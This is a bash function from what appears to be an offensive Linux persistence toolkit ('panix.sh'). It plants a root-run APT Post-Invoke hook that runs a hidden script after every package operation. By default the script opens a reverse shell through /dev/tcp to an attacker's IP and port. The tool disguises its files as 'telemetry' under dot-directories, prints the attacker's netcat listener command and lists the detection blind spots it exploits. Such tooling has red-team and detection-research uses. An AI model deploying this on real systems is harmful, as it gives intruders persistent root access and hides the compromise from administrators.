setup_dpkg_hooks() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# dpkg post-invoke hooks persistence.
	#
	# Abuses dpkg's hook mechanism to execute a command after every package
	# installation, upgrade, or removal. The hook runs as root.
	#
	# Two injection methods:
	#   1. /etc/apt/apt.conf.d/ — fires on every apt/apt-get operation
	#   2. /etc/dpkg/dpkg.cfg.d/ — fires on every dpkg invocation
	#
	# We use the APT hook method (more reliable, fires on apt install/upgrade/remove).
	#
	# Hook format: DPkg::Post-Invoke { "command"; };
	#
	# Root only: requires write access to /etc/apt/apt.conf.d/
	# Debian/Ubuntu only (dpkg-based systems)
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_dpkg_hooks() {
		echo "Usage: ./panix.sh --dpkg-hooks [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --dpkg-hooks --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --dpkg-hooks --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_dpkg_hooks
				exit 0
				;;
			* )
				echo "Invalid option for --dpkg-hooks: $1"
				echo "Try './panix.sh --dpkg-hooks --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if ! check_root; then
		echo "Error: --dpkg-hooks requires root privileges."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --dpkg-hooks --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		exit 1
	fi

	# Check if dpkg/apt is available
	if ! command -v dpkg &>/dev/null; then
		echo "[-] dpkg is not available. This technique requires a Debian/Ubuntu system."
		exit 1
	fi

	if [[ ! -d /etc/apt/apt.conf.d ]]; then
		echo "[-] /etc/apt/apt.conf.d/ does not exist. APT may not be configured."
		exit 1
	fi

	# Create payload script
	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.dpkg-hook-payload"
	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Package management telemetry helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 60 seconds
_dh_lf="/tmp/.dpkg-hook.lock"
_dh_cd=60
if [ -f "\$_dh_lf" ]; then
    _dh_lt=\$(stat -c %Y "\$_dh_lf" 2>/dev/null || echo 0)
    _dh_now=\$(date +%s)
    if [ \$((_dh_now - _dh_lt)) -lt \$_dh_cd ]; then
        exit 0
    fi
fi
touch "\$_dh_lf" 2>/dev/null

nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Package management telemetry helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 60 seconds
_dh_lf="/tmp/.dpkg-hook.lock"
_dh_cd=60
if [ -f "\$_dh_lf" ]; then
    _dh_lt=\$(stat -c %Y "\$_dh_lf" 2>/dev/null || echo 0)
    _dh_now=\$(date +%s)
    if [ \$((_dh_now - _dh_lt)) -lt \$_dh_cd ]; then
        exit 0
    fi
fi
touch "\$_dh_lf" 2>/dev/null

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# Create APT hook configuration
	local apt_hook="/etc/apt/apt.conf.d/99panix-telemetry"
	cat > "$apt_hook" << EOF
// PANIX dpkg post-invoke hook
// Package installation telemetry and health monitoring
DPkg::Post-Invoke { "${payload_script} >/dev/null 2>&1 &"; };
EOF

	chmod 0644 "$apt_hook"
	echo "[+] Created APT hook: $apt_hook"


	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] dpkg post-invoke hook persistence established!"
	echo "[*] APT hook: $apt_hook"
	echo "[*] Payload: $payload_script"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: Every apt install/upgrade/remove/autoremove operation."
	echo "[*] Runs as root (dpkg runs as root)."
	echo "[*] Rate-limited to once per 60 seconds."
	echo "[*] Survives reboots: yes (apt.conf.d file persists)."
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - /etc/apt/apt.conf.d/ often has many files"
	echo "    - DPkg::Post-Invoke is a legitimate hook mechanism"
	echo "    - Fires during expected admin operations (installing packages)"
	echo ""
	echo "[*] To test: sudo apt install --reinstall coreutils"
}
